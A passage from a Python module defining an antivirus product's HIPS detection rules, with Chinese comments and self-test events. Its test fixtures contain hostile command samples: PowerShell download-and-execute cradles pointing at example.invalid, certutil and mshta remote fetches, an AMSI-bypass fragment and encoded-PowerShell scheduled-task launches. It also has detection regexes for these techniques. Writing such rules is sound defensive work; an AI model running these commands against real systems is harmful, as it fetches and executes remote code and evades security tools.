"""DreamAV 原创 HIPS 规则库（低误报优先，分域可审计）。

设计说明
--------
- 本模块只包含 DreamAV 自己的规则数据与构造器，不复制任何第三方产品的规则文本、
  内部路径、私有常量或规则编号；分域方式借鉴通用 HIPS 的“执行 / 持久化 / 凭据与
  完整性 / 注入 / 边界”思路，但所有条件、样例与命名均按本仓库事件模型重新设计。
- 规则采用“精确条件 + 默认仅观测/通知”的保守策略：每条规则都带正例与反例自测，
  可以在规则工作台里只读回放、逐条件解释，再由用户决定是否升级动作。
- 五组独立 HIPS 规则包（``pack_hips_*``）与三个兼容旧规则包（``pack_script_behavior``、
  ``pack_persistence_files``、``pack_network_memory``）共同组成 ``HIPS_RULE_PACKS``。
  旧规则包保留原有 ID 与规则数量，但收紧了容易误报的宽泛匹配并补充了反例。
"""

from __future__ import annotations

from typing import Any

# 规则来源标记保持与历史规则包一致（source=pack），便于工作台统一展示与导入导出。
_SOURCE = "pack"
_OBSERVE_NOTIFY = ["observe", "notify"]
_OBSERVE_NOTIFY_ASK = ["observe", "notify", "ask"]
_REG_ACTIONS = ["set", "create", "setvalue", "delete", "modify", "observed", "restored", "failed"]
_FILE_ACTIONS = ["create", "write", "rename", "move", "setvalue", "modify", "observed", "restored"]


def _proc_event(command: str, path: str, **extra: Any) -> dict[str, Any]:
    event: dict[str, Any] = {
        "kind": "process",
        "action": "observed",
        "path": path,
        "name": path.replace("/", "\\").rsplit("\\", 1)[-1],
        "command": command,
    }
    event.update(extra)
    return event


def _reg_event(target: str, action: str = "set", **extra: Any) -> dict[str, Any]:
    event: dict[str, Any] = {"kind": "registry", "action": action, "target": target}
    event.update(extra)
    return event


def _file_event(target: str, action: str = "write", **extra: Any) -> dict[str, Any]:
    event: dict[str, Any] = {"kind": "file", "action": action, "target": target}
    event.update(extra)
    return event


def _driver_event(path: str, action: str = "load", **extra: Any) -> dict[str, Any]:
    event: dict[str, Any] = {"kind": "driver", "action": action, "target_path": path}
    event.update(extra)
    return event


def _tests(rule_id: str, positives: list[dict[str, Any]],
           negatives: list[dict[str, Any]]) -> list[dict[str, Any]]:
    out: list[dict[str, Any]] = []
    for index, event in enumerate(positives, 1):
        out.append({
            "id": f"{rule_id}_p{index}",
            "name": f"应命中样例 {index}",
            "expect_match": True,
            "event": event,
        })
    for index, event in enumerate(negatives, 1):
        out.append({
            "id": f"{rule_id}_n{index}",
            "name": f"不应命中样例 {index}",
            "expect_match": False,
            "event": event,
        })
    return out


def _cmd_rule(rule_id: str, name: str, description: str, *, processes: list[str],
              pattern: str, folder: str, tags: list[str], severity: str = "high",
              actions: list[str] | None = None, positives: list[dict[str, Any]],
              negatives: list[dict[str, Any]],
              extra_conditions: list[dict[str, Any]] | None = None) -> dict[str, Any]:
    process_conditions = [
        {"field": "process.path", "op": "wildcard", "value": item} for item in processes
    ]
    process_clause: dict[str, Any] = (
        process_conditions[0] if len(process_conditions) == 1 else {"any": process_conditions}
    )
    conditions = [
        {"field": "event.kind", "op": "in", "value": ["process", "behavior"]},
        process_clause,
        {"field": "process.cmdline", "op": "regex", "value": pattern},
    ]
    if extra_conditions:
        conditions.extend(extra_conditions)
    expression = {"all": conditions}
    return {
        "id": rule_id,
        "name": name,
        "description": description,
        "template": "custom",
        "expression": expression,
        "actions": list(actions or _OBSERVE_NOTIFY),
        "severity": severity,
        "folder": folder,
        "source": _SOURCE,
        "tags": tags,
        "tests": _tests(rule_id, positives, negatives),
    }


def _custom_rule(rule_id: str, name: str, description: str, *, expression: dict[str, Any],
                 folder: str, tags: list[str], severity: str = "high",
                 actions: list[str] | None = None, positives: list[dict[str, Any]],
                 negatives: list[dict[str, Any]]) -> dict[str, Any]:
    return {
        "id": rule_id,
        "name": name,
        "description": description,
        "template": "custom",
        "expression": expression,
        "actions": list(actions or _OBSERVE_NOTIFY),
        "severity": severity,
        "folder": folder,
        "source": _SOURCE,
        "tags": tags,
        "tests": _tests(rule_id, positives, negatives),
    }


def _registry_tamper_expr(*, key_pattern: str, value_names: list[str] | None = None,
                          key_suffixes: list[str] | None = None,
                          extra_any: list[dict[str, Any]] | None = None) -> dict[str, Any]:
    """构造同时兼容 ``target=key|value`` 与 Guard 拼接事件路径的注册表条件。

    Guard 的注册表加固事件常把值名拼在 ``path`` 末尾，而测试/外部事件常使用
    ``target=key|value``。两条路径任一命中即可，同时要求键前缀精确匹配，避免
    仅凭宽泛的键通配误报。
    """
    alternatives: list[dict[str, Any]] = []
    if value_names:
        alternatives.append({"field": "registry.value", "op": "in", "value": list(value_names)})
    for suffix in key_suffixes or []:
        alternatives.append({"field": "registry.key", "op": "wildcard", "value": suffix})
    for cond in extra_any or []:
        alternatives.append(cond)
    if not alternatives:
        raise ValueError("registry tamper rule requires at least one value/key suffix condition")
    tail = alternatives[0] if len(alternatives) == 1 else {"any": alternatives}
    return {"all": [
        {"field": "event.kind", "op": "eq", "value": "registry"},
        {"field": "event.action", "op": "in", "value": list(_REG_ACTIONS)},
        {"field": "registry.key", "op": "wildcard", "value": key_pattern},
        tail,
    ]}


# ---------------------------------------------------------------------------
# 一、兼容旧规则包（保留原 ID 与规则数量，收紧宽泛条件、补充反例）
# ---------------------------------------------------------------------------

_SCRIPT_BEHAVIOR_PACK: dict[str, Any] = {
    "id": "pack_script_behavior",
    "name": "脚本与命令行行为",
    "category": "进程与脚本",
    "description": "审计 PowerShell 编码/下载命令、MSHTA 远程加载与 WScript 临时目录脚本执行；默认只观察和通知，不直接处置。",
    "rules": [
        {
            "id": "pack_ps_encoded_command",
            "name": "PowerShell 编码命令",
            "description": "PowerShell 命令行携带 -enc/-EncodedCommand 且后接长度足够的 Base64 片段；避免把 -Encoding UTF8 等正常参数误判为编码载荷。",
            "template": "command_behavior",
            "params": {
                "process": "*powershell.exe",
                "command": r"(?i)(?:^|\s)-(?:e|en|enc|encoded|encodedcommand)\s+[\"']?[a-z0-9+/]{3,}={0,2}",
                "operator": "regex",
            },
            "actions": ["observe", "notify"], "severity": "medium",
            "folder": "规则包/脚本行为", "source": _SOURCE,
            "tags": ["hips", "script", "powershell", "encoding"],
            "tests": _tests("pack_ps_encoded_command", [
                _proc_event("powershell.exe -NoProfile -enc SQBFAFgA",
                            r"C:\Windows\System32\powershell.exe"),
            ], [
                _proc_event("powershell.exe -NoProfile Get-Date",
                            r"C:\Windows\System32\powershell.exe"),
                _proc_event("powershell.exe -NoProfile -Encoding UTF8 -Command Get-Date",
                            r"C:\Windows\System32\powershell.exe"),
            ]),
        },
        {
            "id": "pack_ps_download_string",
            "name": "PowerShell 内存下载执行",
            "description": "PowerShell 命令行出现 DownloadString，常见于从网络拉取脚本并在内存执行。",
            "template": "command_behavior",
            "params": {"process": "*powershell.exe", "command": "downloadstring", "operator": "contains"},
            "actions": ["observe", "notify"], "severity": "high",
            "folder": "规则包/脚本行为", "source": _SOURCE,
            "tags": ["hips", "script", "powershell", "download"],
            "tests": _tests("pack_ps_download_string", [
                _proc_event("IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')",
                            r"C:\Windows\System32\powershell.exe"),
            ], [
                _proc_event("powershell.exe -NoProfile Get-Process | Select-Object -First 5",
                            r"C:\Windows\System32\powershell.exe"),
            ]),
        },
        {
            "id": "pack_mshta_remote_hta",
            "name": "MSHTA 远程 HTA 加载",
            "description": "mshta.exe 命令行携带 http/https 远程地址，可能加载远程 HTA 内容；本地路径中含 http 字样不命中。",
            "template": "command_behavior",
            "params": {"process": "*mshta.exe", "command": r"(?i)https?://", "operator": "regex"},
            "actions": ["observe", "notify"], "severity": "medium",
            "folder": "规则包/脚本行为", "source": _SOURCE,
            "tags": ["hips", "script", "mshta", "remote"],
            "tests": _tests("pack_mshta_remote_hta", [
                _proc_event("mshta.exe http://example.invalid/a.hta",
                            r"C:\Windows\System32\mshta.exe"),
            ], [
                _proc_event("mshta.exe about:blank", r"C:\Windows\System32\mshta.exe"),
                _proc_event(r"mshta.exe C:\http\local.hta", r"C:\Windows\System32\mshta.exe"),
            ]),
        },
        {
            "id": "pack_wscript_temp_script",
            "name": "WScript 执行临时目录脚本",
            "description": "wscript.exe 命令行引用 Temp 目录下的脚本文件，常见于释放脚本后启动；仅按路径片段匹配，不匹配 Temp2/attempt 等相似目录。",
            "template": "command_behavior",
            "params": {
                "process": "*wscript.exe",
                "command": r"(?i)(?:^|[\s\"'])[^\"'\r\n]*\\temp\\[^\"'\r\n]*\.(?:js|jse|vbs|vbe|wsf|hta)\b",
                "operator": "regex",
            },
            "actions": ["observe", "notify"], "severity": "medium",
            "folder": "规则包/脚本行为", "source": _SOURCE,
            "tags": ["hips", "script", "wscript", "temp"],
            "tests": _tests("pack_wscript_temp_script", [
                _proc_event(r"wscript.exe C:\Users\Public\Temp\updater.js",
                            r"C:\Windows\System32\wscript.exe"),
            ], [
                _proc_event(r"wscript.exe C:\Scripts\inventory.js",
                            r"C:\Windows\System32\wscript.exe"),
                _proc_event(r"wscript.exe C:\Temp2\attempt.js",
                            r"C:\Windows\System32\wscript.exe"),
            ]),
        },
    ],
}

_PERSISTENCE_FILES_PACK: dict[str, Any] = {
    "id": "pack_persistence_files",
    "name": "持久化与文件投放",
    "category": "持久化",
    "description": "审计 Run/RunOnce 启动项写入、临时目录可执行文件投放、启动文件夹文件与临时目录驱动文件加载；默认只观察和通知。",
    "rules": [
        {
            "id": "pack_reg_run_key_write",
            "name": "Run 启动项写入",
            "description": "写入当前用户或本机 CurrentVersion\\Run / RunOnce 启动项键值；排除 RunMRU 等相似键名。",
            "template": "custom",
            "expression": {
                "all": [
                    {"field": "event.kind", "op": "eq", "value": "registry"},
                    {"field": "event.action", "op": "in", "value": list(_REG_ACTIONS)},
                    {"field": "registry.key", "op": "regex",
                     "value": r"(?i)\\currentversion\\(?:run|runonce)(?:$|\\)"},
                ],
            },
            "actions": ["observe", "notify"], "severity": "medium",
            "folder": "规则包/持久化", "source": _SOURCE,
            "tags": ["hips", "persistence", "registry", "autostart"],
            "tests": _tests("pack_reg_run_key_write", [
                _reg_event(r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run|Updater"),
            ], [
                _reg_event(r"HKCU\Software\Vendor\App|Theme"),
                _reg_event(r"HKCU\Software\Microsoft\Windows\CurrentVersion\RunMRU|MRUList"),
            ]),
        },
        {
            "id": "pack_file_temp_executable",
            "name": "临时目录可执行文件投放",
            "description": "向 Temp 路径写入、创建或观察到 exe、scr、bat、cmd 等可执行文件。",
            "template": "file_drop",
            "params": {"path": r"*\Temp\*", "extension": ".exe,.scr,.bat,.cmd",
                       "actions": _FILE_ACTIONS},
            "actions": ["observe", "notify"], "severity": "medium",
            "folder": "规则包/持久化", "source": _SOURCE,
            "tags": ["hips", "file", "temp", "executable"],
            "tests": _tests("pack_file_temp_executable", [
                _file_event(r"C:\Users\Public\Temp\drop.exe"),
            ], [
                _file_event(r"C:\Users\Public\Temp\readme.txt"),
            ]),
        },
        {
            "id": "pack_startup_folder_drop",
            "name": "启动文件夹文件投放",
            "description": "向 Start Menu\\Programs\\Startup 写入脚本或可执行文件；常见合法快捷方式 .lnk 不命中。",
            "template": "file_drop",
            "params": {"path": r"*\Start Menu\Programs\Startup\*",
                       "extension": ".exe,.bat,.cmd,.ps1,.vbs,.js,.hta,.scr",
                       "actions": _FILE_ACTIONS},
            "actions": ["observe", "notify"], "severity": "medium",
            "folder": "规则包/持久化", "source": _SOURCE,
            "tags": ["hips", "persistence", "startup"],
            "tests": _tests("pack_startup_folder_drop", [
                _file_event(
                    r"C:\Users\Public\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\upd.bat",
                    "create"),
            ], [
                _file_event(
                    r"C:\Users\Public\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\notes.txt",
                    "create"),
                _file_event(
                    r"C:\Users\Public\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\OneDrive.lnk",
                    "create"),
            ]),
        },
        {
            "id": "pack_driver_temp_load",
            "name": "临时目录驱动文件加载",
            "description": "驱动加载事件涉及 Temp 路径下的 .sys 文件。",
            "template": "driver_load",
            "params": {"path": r"*\Temp\*.sys", "signer": "*"},
            "actions": ["observe", "notify"], "severity": "high",
            "folder": "规则包/持久化", "source": _SOURCE,
            "tags": ["hips", "driver", "temp"],
            "tests": _tests("pack_driver_temp_load", [
                _driver_event(r"C:\Users\Public\Temp\helper.sys"),
            ], [
                _driver_event(r"C:\Windows\System32\drivers\system.sys"),
            ]),
        },
    ],
}

_NETWORK_MEMORY_PACK: dict[str, Any] = {
    "id": "pack_network_memory",
    "name": "网络与内存审计",
    "category": "网络与内存",
    "description": "审计脚本解释器访问常见可疑端口，以及内存防护发现的可执行内存改写行为；默认只观察和通知。",
    "rules": [
        {
            "id": "pack_script_suspicious_port",
            "name": "脚本解释器访问可疑端口",
            "description": "PowerShell、WScript、MSHTA 或 cmd 访问 4444/1337/6667/31337 等常见可疑端口。",
            "template": "custom",
            "expression": {"all": [
                {"field": "event.kind", "op": "eq", "value": "network"},
                {"field": "process.name", "op": "in",
                 "value": ["powershell.exe", "wscript.exe", "mshta.exe", "cmd.exe"]},
                {"field": "network.port", "op": "in", "value": [4444, 1337, 6667, 31337]},
            ]},
            "actions": ["observe", "notify"], "severity": "medium",
            "folder": "规则包/网络与内存", "source": _SOURCE,
            "tags": ["hips", "network", "script", "port"],
            "tests": _tests("pack_script_suspicious_port", [
                {"kind": "network", "action": "connect", "process_name": "powershell.exe",
                 "remote_port": 4444},
            ], [
                {"kind": "network", "action": "connect", "process_name": "powershell.exe",
                 "remote_port": 443},
            ]),
        },
        {
            "id": "pack_memory_rwx_malicious",
            "name": "可执行内存改写判定",
            "description": "内存防护判定为 malicious，且涉及 PAGE_EXECUTE 类保护属性变化。",
            "template": "memory_event",
            "params": {"process": "*", "verdict": "malicious", "protection": "*execute*"},
            "actions": ["observe", "notify"], "severity": "high",
            "folder": "规则包/网络与内存", "source": _SOURCE,
            "tags": ["hips", "memory", "rwx"],
            "tests": _tests("pack_memory_rwx_malicious", [
                {"kind": "memory", "action": "protect", "process_path": r"C:\Temp\worker.exe",
                 "verdict": "malicious", "new_protection": "PAGE_EXECUTE_READWRITE"},
            ], [
                {"kind": "memory", "action": "protect", "process_path": r"C:\Temp\worker.exe",
                 "verdict": "info", "new_protection": "PAGE_READONLY"},
            ]),
        },
    ],
}

# ---------------------------------------------------------------------------
# 二、DreamAV HIPS·执行链与脚本（原创）
# ---------------------------------------------------------------------------

_PS_PROCESSES = ["*powershell.exe", "*pwsh.exe"]
_SCRIPT_HOSTS = ["*powershell.exe", "*pwsh.exe", "*cscript.exe", "*wscript.exe",
                 "*cmd.exe", "*mshta.exe"]

_EXECUTION_PACK: dict[str, Any] = {
    "id": "pack_hips_execution",
    "name": "HIPS·执行链与脚本",
    "category": "HIPS/执行链",
    "description": "从脚本编码、内存下载、AMSI 绕过、远程模块加载到 Office 子进程链，按“意图组合”识别高风险执行行为；默认仅观测和通知。",
    "rules": [
        _cmd_rule(
            "pack_hips_ps_encoded_payload",
            "PowerShell 编码载荷执行",
            "PowerShell/Pwsh 使用 -enc/-EncodedCommand 携带非空 Base64 片段；正常 -Encoding 参数不命中。",
            processes=_PS_PROCESSES,
            pattern=r"(?i)(?:^|\s)-(?:e|en|enc|encoded|encodedcommand)\s+[\"']?[a-z0-9+/]{3,}={0,2}",
            folder="HIPS/执行链", tags=["hips", "execution", "powershell", "encoded"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(r"powershell.exe -NoProfile -EncodedCommand SQBFAFgA",
                                   r"C:\Windows\System32\powershell.exe")],
            negatives=[
                _proc_event(r"powershell.exe -NoProfile -Encoding UTF8 -Command Get-Date",
                            r"C:\Windows\System32\powershell.exe"),
                _proc_event(r"pwsh.exe -NoProfile -ExecutionPolicy Bypass -File .\build.ps1",
                            r"C:\Program Files\PowerShell\7\pwsh.exe"),
            ],
        ),
        _cmd_rule(
            "pack_hips_ps_download_cradle",
            "PowerShell/Pwsh 远程下载执行链",
            "PowerShell/Pwsh 用 DownloadString/DownloadFile/WebClient 拉取 http(s)，或 Invoke-WebRequest/IWR/Invoke-RestMethod/BITS 与 IEX/Invoke-Expression/Start-Process 组合；单独正常 Invoke-WebRequest 下载不命中。",
            processes=_PS_PROCESSES,
            pattern=(r"(?i)(?:(?:downloadstring|downloadfile|net\.webclient).{0,160}https?://|"
                     r"(?:invoke-webrequest|\biwr\b|invoke-restmethod|\birm\b|start-bitstransfer)"
                     r".{0,160}(?:invoke-expression|\biex\b|start-process))"),
            folder="HIPS/执行链", tags=["hips", "execution", "powershell", "download"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[
                _proc_event(
                    r"IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')",
                    r"C:\Windows\System32\powershell.exe"),
                _proc_event(
                    r"iwr http://example.invalid/a.ps1 -UseBasicParsing | iex",
                    r"C:\Windows\System32\powershell.exe"),
            ],
            negatives=[
                _proc_event(r"Get-ChildItem C:\; Write-Output 'https://example.invalid/docs'",
                            r"C:\Windows\System32\powershell.exe"),
                _proc_event(r"Invoke-WebRequest -Uri https://example.invalid/status -UseBasicParsing",
                            r"C:\Windows\System32\powershell.exe"),
                _proc_event(r"Get-Process | Select-Object -First 5",
                            r"C:\Program Files\PowerShell\7\pwsh.exe"),
            ],
        ),
        _cmd_rule(
            "pack_hips_ps_amsi_bypass",
            "AMSI/ETW 绕过脚本痕迹",
            "PowerShell/Pwsh 命令行出现 amsiInitFailed、AmsiUtils 反射改写、amsi.dll 内存补丁或 COMPlus_ETWEnabled=0 等规避检测痕迹；限制在 PowerShell 进程内，cmd 普通文本不命中。",
            processes=_PS_PROCESSES,
            pattern=(r"(?i)(?:amsiinitfailed|amsiutils|amsi\.dll[^\r\n]{0,80}"
                     r"(?:virtualprotect|writeprocessmemory)|complus_etwenabled\s*=\s*0|"
                     r"amsi\s*(?:bypass|绕过))"),
            folder="HIPS/执行链", tags=["hips", "execution", "amsi", "evasion"],
            severity="critical", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(
                r"powershell -NoProfile -Command [Ref].Assembly.GetTypes() | ? {$_.Name -like 'AmsiUtils'}",
                r"C:\Windows\System32\powershell.exe")],
            negatives=[
                _proc_event(r"powershell.exe -NoProfile -Command Get-MpComputerStatus",
                            r"C:\Windows\System32\powershell.exe"),
                _proc_event(r"set COMPlus_ETWEnabled=1", r"C:\Windows\System32\cmd.exe"),
            ],
        ),
        _cmd_rule(
            "pack_hips_lolbin_scriptlet_remote",
            "LOLBin 远程脚本组件加载",
            "mshta/regsvr32/rundll32 命令行指向 http(s)、UNC 共享或 scriptlet 协议，覆盖远程 HTA、Squiblydoo 与远程 DLL 加载。",
            processes=["*mshta.exe", "*regsvr32.exe", "*rundll32.exe"],
            pattern=r"(?i)(?:https?://|\\\\[a-z0-9_.-]+\\[^\s\"']*|(?:javascript|vbscript):)",
            folder="HIPS/执行链", tags=["hips", "execution", "lolbin", "remote"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(r"mshta.exe http://example.invalid/payload.hta",
                                   r"C:\Windows\System32\mshta.exe")],
            negatives=[
                _proc_event(r"mshta.exe about:blank", r"C:\Windows\System32\mshta.exe"),
                _proc_event(r"regsvr32.exe /s C:\Windows\System32\vbscript.dll",
                            r"C:\Windows\System32\regsvr32.exe"),
            ],
        ),
        _cmd_rule(
            "pack_hips_certutil_bits_download",
            "CertUtil/BITSAdmin 网络下载",
            "certutil 使用 -urlcache/-decode 且命令行含 http(s)，或 bitsadmin 使用 /transfer、/download、/addfile 指向远程地址。",
            processes=["*certutil.exe", "*bitsadmin.exe"],
            pattern=(r"(?i)(?:\bcertutil(?:\.exe)?\b.{0,160}(?:-urlcache|-decode|-decodehex)"
                     r".{0,160}https?://|\bbitsadmin(?:\.exe)?\b.{0,160}"
                     r"(?:/transfer|/download|/addfile).{0,160}https?://)"),
            folder="HIPS/执行链", tags=["hips", "execution", "lolbin", "download"],
            severity="high", actions=_OBSERVE_NOTIFY,
            positives=[_proc_event(r"certutil.exe -urlcache -split -f http://example.invalid/a.bin a.bin",
                                   r"C:\Windows\System32\certutil.exe")],
            negatives=[
                _proc_event(r"certutil.exe -hashfile C:\Windows\notepad.exe SHA256",
                            r"C:\Windows\System32\certutil.exe"),
                _proc_event(r"bitsadmin.exe /list /allusers",
                            r"C:\Windows\System32\bitsadmin.exe"),
            ],
        ),
        _custom_rule(
            "pack_hips_office_child_shell",
            "Office 进程拉起脚本宿主",
            "WINWORD/EXCEL/POWERPNT/OUTLOOK/MSACCESS 直接启动 PowerShell、cmd、mshta、脚本宿主或 regsvr32，常见于宏/文档漏洞利用后的子进程链。",
            expression={"all": [
                {"field": "event.kind", "op": "eq", "value": "process"},
                {"field": "process.parent", "op": "in",
                 "value": ["WINWORD.EXE", "EXCEL.EXE", "POWERPNT.EXE", "OUTLOOK.EXE", "MSACCESS.EXE"]},
                {"field": "process.name", "op": "in",
                 "value": ["powershell.exe", "pwsh.exe", "cmd.exe", "mshta.exe",
                           "wscript.exe", "cscript.exe", "rundll32.exe", "regsvr32.exe"]},
            ]},
            folder="HIPS/执行链", tags=["hips", "execution", "office", "process-chain"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(r"powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgA",
                                   r"C:\Windows\System32\powershell.exe",
                                   parent="WINWORD.EXE")],
            negatives=[
                _proc_event(r"powershell.exe -NoProfile Get-Date",
                            r"C:\Windows\System32\powershell.exe", parent="explorer.exe"),
                _proc_event(r"notepad.exe C:\Users\Public\notes.txt",
                            r"C:\Windows\System32\notepad.exe", parent="WINWORD.EXE"),
            ],
        ),
        _cmd_rule(
            "pack_hips_ps_frombase64_iex",
            "PowerShell Base64 解码后执行",
            "PowerShell/Pwsh 命令行同时出现 Base64 解码/ScriptBlock 创建与 Invoke-Expression/IEX；仅解码查看数据不命中。",
            processes=_PS_PROCESSES,
            pattern=r"(?i)(?:FromBase64String|ScriptBlock\]::Create)",
            extra_conditions=[
                {"field": "process.cmdline", "op": "regex",
                 "value": r"(?i)(?:invoke-expression|\biex\b)"},
            ],
            folder="HIPS/执行链", tags=["hips", "execution", "powershell", "obfuscation"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(
                r"powershell.exe -NoProfile -Command $s=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('SQBFAFgA')); iex $s",
                r"C:\Windows\System32\powershell.exe")],
            negatives=[
                _proc_event(r"powershell.exe -Command [Convert]::FromBase64String('SGVsbG8=')",
                            r"C:\Windows\System32\powershell.exe"),
                _proc_event(r"powershell.exe -NoProfile -Command Get-Date",
                            r"C:\Windows\System32\powershell.exe"),
            ],
        ),
        _cmd_rule(
            "pack_hips_msiexec_remote_msi",
            "MSIExec 从 HTTP/UNC 安装远程包",
            "msiexec 使用 /i 或 /package 指向 http(s) 或 UNC 共享的 .msi；本地 Program Files 安装包不命中。",
            processes=["*msiexec.exe"],
            pattern=(r"(?i)(?:^|\s)/(?:i|package)\b.{0,180}"
                     r"(?:https?://|\\\\[a-z0-9_.-]+\\[^\s\"']*\.msi\b)"),
            folder="HIPS/执行链", tags=["hips", "execution", "msi", "remote"],
            severity="high", actions=_OBSERVE_NOTIFY,
            positives=[_proc_event(r"msiexec.exe /i http://example.invalid/a.msi /qn",
                                   r"C:\Windows\System32\msiexec.exe")],
            negatives=[
                _proc_event(r"msiexec.exe /i C:\Program Files\Vendor\setup.msi /qn",
                            r"C:\Windows\System32\msiexec.exe"),
                _proc_event(r"msiexec.exe /x {11111111-1111-1111-1111-111111111111} /qn",
                            r"C:\Windows\System32\msiexec.exe"),
            ],
        ),
        _cmd_rule(
            "pack_hips_schtasks_script_payload",
            "计划任务注册脚本载荷",
            "schtasks /create 使用 /tr 指向 PowerShell、mshta、脚本宿主、CertUtil/BITS 或 Temp/Public/Downloads 路径；普通 Program Files 程序任务不命中。",
            processes=["*schtasks.exe", * _SCRIPT_HOSTS],
            pattern=r"(?i)(?:^|\s)/create\b",
            extra_conditions=[
                {"field": "process.cmdline", "op": "regex",
                 "value": (r"(?i)/tr(?:\s+|=)\s*.{0,200}(?:powershell|pwsh|mshta|wscript|"
                           r"cscript|certutil|bitsadmin|\\temp\\|\\users\\public\\|\\downloads\\)")},
            ],
            folder="HIPS/执行链", tags=["hips", "execution", "task", "persistence"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(
                r"schtasks.exe /create /tn Updater /tr powershell.exe -NoProfile -enc SQBFAFgA /sc onlogon",
                r"C:\Windows\System32\schtasks.exe")],
            negatives=[
                _proc_event(r"schtasks.exe /create /tn Backup /tr C:\Program Files\Vendor\backup.exe /sc daily",
                            r"C:\Windows\System32\schtasks.exe"),
                _proc_event(r"schtasks.exe /create /tn powershell-updater /tr C:\Program Files\Vendor\backup.exe /sc daily",
                            r"C:\Windows\System32\schtasks.exe"),
                _proc_event(r"schtasks.exe /query /tn powershell-updater",
                            r"C:\Windows\System32\schtasks.exe"),
            ],
        ),
        _cmd_rule(
            "pack_hips_wmic_process_create_lolbin",
            "WMIC 远程创建脚本宿主进程",
            "wmic process call create 启动 PowerShell、mshta、脚本宿主、CertUtil/BITS 或用户可写目录程序；普通程序路径不命中。",
            processes=["*wmic.exe", "*cmd.exe", * _PS_PROCESSES],
            pattern=r"(?i)\bprocess\s+call\s+create\b",
            extra_conditions=[
                {"field": "process.cmdline", "op": "regex",
                 "value": (r"(?i)(?:powershell|pwsh|mshta|wscript|cscript|certutil|"
                           r"bitsadmin|\\temp\\|\\users\\public\\|\\downloads\\)")},
            ],
            folder="HIPS/执行链", tags=["hips", "execution", "wmic"],
            severity="high", actions=_OBSERVE_NOTIFY,
            positives=[_proc_event(r"wmic.exe process call create powershell.exe -enc SQBFAFgA",
                                   r"C:\Windows\System32\wbem\wmic.exe")],
            negatives=[
                _proc_event(r"wmic.exe process call create C:\Program Files\Vendor\app.exe",
                            r"C:\Windows\System32\wbem\wmic.exe"),
                _proc_event(r"wmic.exe process get name",
                            r"C:\Windows\System32\wbem\wmic.exe"),
            ],
        ),
        _cmd_rule(
            "pack_hips_regsvr32_scrobj_scriptlet",
            "RegSvr32 加载 Scriptlet/本地 SCT",
            "regsvr32 命令行引用 scrobj.dll 或 /i: 指向 .sct/.xml/.jpg/.png/URL/UNC，覆盖 Scriptlet 执行；普通 DLL 注册不命中。",
            processes=["*regsvr32.exe"],
            pattern=(r"(?i)(?:\bscrobj\.dll\b|(?:^|\s)/i:"
                     r"(?:[^\"\s]+\.(?:sct|xml|jpg|png)|https?://|\\\\))"),
            folder="HIPS/执行链", tags=["hips", "execution", "regsvr32", "scriptlet"],
            severity="high", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_proc_event(
                r"regsvr32.exe /s /n /u /i:C:\Users\Public\Temp\a.sct scrobj.dll",
                r"C:\Windows\System32\regsvr32.exe")],
            negatives=[
                _proc_event(r"regsvr32.exe /s C:\Windows\System32\vbscript.dll",
                            r"C:\Windows\System32\regsvr32.exe"),
                _proc_event(r"regsvr32.exe /s /i:C:\Program Files\Vendor\reg.ocx",
                            r"C:\Windows\System32\regsvr32.exe"),
            ],
        ),
    ],
}

# ---------------------------------------------------------------------------
# 三、DreamAV HIPS·持久化与自启动（原创）
# ---------------------------------------------------------------------------

_PERSISTENCE_PACK: dict[str, Any] = {
    "id": "pack_hips_persistence",
    "name": "HIPS·持久化与自启动",
    "category": "HIPS/持久化",
    "description": "覆盖 IFEO、AppInit、Winlogon、HKCU COM 劫持、Defender 策略篡改、计划任务/服务/自启动项指向用户可写目录与启动文件夹投放；默认观测和通知。",
    "rules": [
        _custom_rule(
            "pack_hips_reg_ifeo_debugger",
            "IFEO Debugger 映像劫持",
            "注册表 Image File Execution Options 下写入 Debugger 值，同时兼容 target 竖线值名与 Guard 拼接路径事件。",
            expression=_registry_tamper_expr(
                key_pattern=r"*\Image File Execution Options*",
                value_names=["Debugger"],
                key_suffixes=[r"*\Image File Execution Options\*\Debugger"],
            ),
            folder="HIPS/持久化", tags=["hips", "persistence", "ifeo"],
            severity="critical", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_reg_event(
                r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\notepad.exe|Debugger")],
            negatives=[
                _reg_event(
                    r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\notepad.exe|GlobalFlag"),
                _reg_event(r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run|Updater"),
            ],
        ),
        _custom_rule(
            "pack_hips_reg_appinit_dlls",
            "AppInit_DLLs 全局注入项写入",
            "写入 AppInit_DLLs 或 LoadAppInit_DLLs，覆盖 32/64 位 Windows 键；普通 Windows 子键的其他值不命中。",
            expression=_registry_tamper_expr(
                key_pattern=r"*\CurrentVersion\Windows*",
                value_names=["AppInit_DLLs", "LoadAppInit_DLLs"],
                key_suffixes=[r"*\Windows\AppInit_DLLs", r"*\Windows\LoadAppInit_DLLs"],
            ),
            folder="HIPS/持久化", tags=["hips", "persistence", "appinit"],
            severity="critical", actions=_OBSERVE_NOTIFY_ASK,
            positives=[_reg_event(
                r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Windows|AppInit_DLLs")],
            negatives=[
                _reg_event(r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Windows|Shell"),
            ],
        ),
        _custom_rule(
            "pack_hips_reg_winlogon_values",
            "Winlogon 登录链值篡改",
            "写入 Winlogon 的 Shell、Userinit、GinaDLL 或 Taskman 登录链值；AutoAdminLogon 等普通策略值不命中。",
